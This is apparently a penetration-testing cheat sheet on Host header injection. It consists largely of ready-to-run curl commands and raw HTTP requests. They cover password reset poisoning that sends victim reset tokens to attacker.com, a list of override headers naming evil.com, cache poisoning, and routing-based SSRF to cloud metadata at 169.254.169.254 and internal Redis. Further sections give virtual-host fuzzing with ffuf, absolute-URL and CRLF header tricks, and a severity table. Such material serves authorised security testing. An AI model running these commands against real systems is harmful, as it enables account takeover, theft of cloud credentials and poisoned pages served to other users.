# Hunt: Host Header Injection

## Overview

The `Host` header tells the server which virtual host to serve. Applications that trust it without validation are vulnerable to:
- Password reset poisoning → ATO
- Cache poisoning
- SSRF via backend routing
- Web cache deception
- Access to internal virtual hosts

## Password Reset Poisoning

### Attack Flow
1. Trigger password reset for victim email
2. Inject malicious Host header
3. App generates reset link using injected host
4. Reset email contains `https://attacker.com/reset?token=VICTIM_TOKEN`
5. Victim clicks → attacker gets token

### Test
```bash
# Basic host injection
curl -s -X POST https://target.com/forgot-password \
  -H "Host: attacker.com" \
  -d "email=victim@target.com"

# X-Forwarded-Host override
curl -s -X POST https://target.com/forgot-password \
  -H "Host: target.com" \
  -H "X-Forwarded-Host: attacker.com" \
  -d "email=victim@target.com"

# X-Host header
curl -s -X POST https://target.com/forgot-password \
  -H "Host: target.com" \
  -H "X-Host: attacker.com" \
  -d "email=victim@target.com"
```

**Check the reset email**: does it contain `attacker.com`?

## Header Variations to Try

```
Host: evil.com
X-Forwarded-Host: evil.com
X-Host: evil.com
X-Forwarded-Server: evil.com
X-HTTP-Host-Override: evil.com
Forwarded: host=evil.com
X-Forwarded-For: evil.com
X-Real-IP: evil.com
X-Original-Host: evil.com
X-Rewrite-URL: //evil.com/
```

## Cache Poisoning via Host Header

```bash
# Inject Host header to cache a poisoned response
curl -s "https://target.com/" \
  -H "Host: attacker.com" \
  -H "X-Cache-Key: /static/style.css"

# Check if response is cached and served to other users
# Cache key may be based on URL path only (not host)
# → poisoned response served to all users fetching /
```

## Routing-Based SSRF

Internal services often route based on Host header:
```bash
# Try internal service names as Host values
curl http://target.com/api \
  -H "Host: internal-service"

curl http://target.com/ \
  -H "Host: 169.254.169.254"

curl http://target.com/ \
  -H "Host: localhost"

# With port
curl http://target.com/ \
  -H "Host: internal.company.com:6379"
```

## Virtual Host Enumeration (Access Internal Apps)

```bash
# Try internal hostnames on external IP
curl https://target.com/admin \
  -H "Host: admin.internal"

curl https://target.com/ \
  -H "Host: staging.target.com"

curl https://target.com/ \
  -H "Host: dev.target.com"

# Fuzz virtual hosts
ffuf -u https://target.com/ \
  -H "Host: FUZZ.target.com" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs 0
```

## Absolute URL Bypass

Some frameworks allow absolute URLs in the request line:
```
GET https://admin.internal/ HTTP/1.1
Host: target.com
```

Or:
```
GET http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: target.com
```

## Ambiguous Host Headers

```bash
# Duplicate Host header (some parsers take the second)
curl http://target.com/ \
  -H "Host: target.com" \
  -H "Host: attacker.com"

# Host with port override
curl http://target.com/ \
  -H "Host: attacker.com:443"

# Line wrapping (deprecated HTTP/1.1 trick)
curl http://target.com/ \
  -H $'Host: target.com\r\n X-Injected: value'
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Password reset poisoning → ATO | High-Critical |
| Cache poisoning via host header → XSS | High |
| SSRF via host routing (internal access) | High-Critical |
| Cloud metadata access via Host | Critical |
| Internal vhost access | High |
| Password reset poisoning (no email sent in test) | Medium |
